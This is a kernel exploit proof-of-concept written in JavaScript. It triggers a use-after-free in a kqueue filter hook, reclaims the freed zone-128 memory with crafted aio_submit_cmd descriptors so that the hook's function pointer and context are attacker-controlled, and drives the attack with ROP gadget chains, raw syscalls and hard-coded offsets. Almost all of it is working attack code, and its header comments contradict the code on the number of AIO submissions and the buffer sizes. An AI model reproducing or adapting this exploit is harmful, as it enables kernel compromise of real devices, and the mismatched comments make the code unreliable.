// probe254 v2 — EVFILT -15 hook UAF with a persistent zone-128 reclaim and a
// much wider taskqueue backlog.
//
// v1 used 64 decoys / 2 ms: the victim task drained before EV_DELETE, so the
// free had no queued task. Here: 1024 decoys armed in four 256-entry batches
// (victim armed last), 2 ms arm sleep, delete, then 32 aio_submit_cmd n=3
// arrays (120 bytes each, zone 128) and a 40 ms tail.
//
// Descriptor array layout: desc[0]@0x00, desc[1]@0x28, desc[2]@0x50.
//   hook+0x58 (ta_func)    = desc[2].nbytes = 0x1000  (not a CFI thunk)
//   hook+0x60 (ta_context) = desc[2].buf    = scratch
// All three descriptors are pending reads on an idle socketpair.
const P254_DECOYS = 1024;
const P254_BATCH = 256;
const P254_VICTIM = 0x4141;
const P254_AIO = 16;
const P254_NSEC_ARM = 2000000;  // 2 ms
const P254_NSEC_TAIL = 40000000; // 40 ms

let P254_sv, P254_desc, P254_scratch0, P254_scratch1, P254_scratch2;
let P254_ids, P254_tsArm, P254_tsTail, P254_ch, P254_del;

function poc_prepare() {
  P254_sv = malloc(8);
  for (let i = 0; i < 8; i++) write8(P254_sv + i, 0);
  P254_desc = malloc(0x78);
  for (let i = 0; i < 0x78; i++) write8(P254_desc + i, 0);
  P254_scratch0 = malloc(0x100);
  P254_scratch1 = malloc(0x100);
  P254_scratch2 = malloc(0x100);
  for (let i = 0; i < 0x100; i++) { write8(P254_scratch0 + i, 0); write8(P254_scratch1 + i, 0); write8(P254_scratch2 + i, 0); }
  P254_ids = malloc(P254_AIO * 4);
  for (let i = 0; i < P254_AIO * 4; i++) write8(P254_ids + i, 0);
  P254_tsArm = malloc(16);
  write64(P254_tsArm, 0); write64(P254_tsArm + 8, P254_NSEC_ARM);
  P254_tsTail = malloc(16);
  write64(P254_tsTail, 0); write64(P254_tsTail + 8, P254_NSEC_TAIL);
  P254_ch = malloc((P254_DECOYS + 1) * 0x20);
  for (let i = 0; i < P254_DECOYS + 1; i++) {
    const p = P254_ch + i * 0x20;
    write64(p, i === P254_DECOYS ? P254_VICTIM : 0x6000 + i);
    write16(p + 8, -15);
    write16(p + 10, 0x11); // EV_ADD | EV_ONESHOT
    write32(p + 12, 0);
    write64(p + 16, P254_tsArm);
    write64(p + 24, 0);
  }
  P254_del = malloc(0x20);
  write64(P254_del, P254_VICTIM);
  write16(P254_del + 8, -15);
  write16(P254_del + 10, 0x2); // EV_DELETE
  write32(P254_del + 12, 0);
  write64(P254_del + 16, 0);
  write64(P254_del + 24, 0);
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const STORE_EDI = b + 0x2bc07;
  const SOCKPAIR = S(0x1cb00);
  const KQUEUE = S(0x1d2d0);
  const KEVENT = S(0x1b4b0);
  const AIO_SUBMIT = S(0x1d5d0);

  const d = (i, nbytes, buf) => {
    const p = P254_desc + i * 0x28;
    write64(p, 0);
    write64(p + 8, nbytes);
    write64(p + 0x10, buf);
    write64(p + 0x18, 0);
  };
  d(0, 0x100, P254_scratch0);
  d(1, 0x100, P254_scratch1);
  d(2, 0x100, P254_scratch2); // ta_func = 0x100, ta_context = scratch2

  const calls = [];
  const kqSlot = (() => {
    const slot = native_context.stage.backing + 0xc000 + (calls.length + 1) * 8;
    calls.push({ address: KQUEUE, args: [], tag: 'kq' });
    return slot;
  })();
  const nextSlot = () => native_context.stage.backing + 0xc000 + (calls.length + 1) * 8;

  calls.push({ address: SOCKPAIR, args: [1, 1, 0, P254_sv], tag: 'sp' });
  calls.push({ raw: [
    t.pop_rdi, P254_sv, MOV_EDI, t.pop_rsi, P254_desc + 0x20, STORE_EDI,
    t.pop_rdi, P254_sv, MOV_EDI, t.pop_rsi, P254_desc + 0x48, STORE_EDI,
    t.pop_rdi, P254_sv, MOV_EDI, t.pop_rsi, P254_desc + 0x70, STORE_EDI,
  ], tag: 'fd' });

  const rawKevent = (change, nchanges, tag) => {
    const self = nextSlot();
    calls.push({ raw: [
      t.pop_rax, 363, t.pop_rdi, kqSlot, MOV_EDI, t.pop_rsi, change,
      t.pop_rdx, nchanges, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
      KEVENT, t.pop_rdi, self, t.store_rax,
    ], tag });
  };

  // Arm 1024 decoys in four 256-entry batches (victim entry is last, index 1024).
  for (let b = 0; b < P254_DECOYS / P254_BATCH; b++) {
    rawKevent(P254_ch + b * P254_BATCH * 0x20, P254_BATCH, 'arm' + b);
  }
  // Arm the victim last so its task lands at the tail of the backlog.
  rawKevent(P254_ch + P254_DECOYS * 0x20, 1, 'armVictim');
  calls.push({ rax: 240, address: t.syscall_wrapper, args: [P254_tsArm, 0, 0, 0, 0, 0], tag: 'sleepArm' });
  rawKevent(P254_del, 1, 'del'); // free(hook); task already queued

  for (let i = 0; i < P254_AIO; i++) {
    const idp = P254_ids + i * 4;
    calls.push({ address: AIO_SUBMIT, args: [1, P254_desc, 3, 3, idp], tag: 'aio' + i });
  }
  calls.push({ rax: 240, address: t.syscall_wrapper, args: [P254_tsTail, 0, 0, 0, 0, 0], tag: 'sleepTail' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}

function poc_done() { return true; }
function poc_finish() {
  beacon('P254', `decoys=${P254_DECOYS}|aio=${P254_AIO}|victim=0x${P254_VICTIM.toString(16)}`);
}
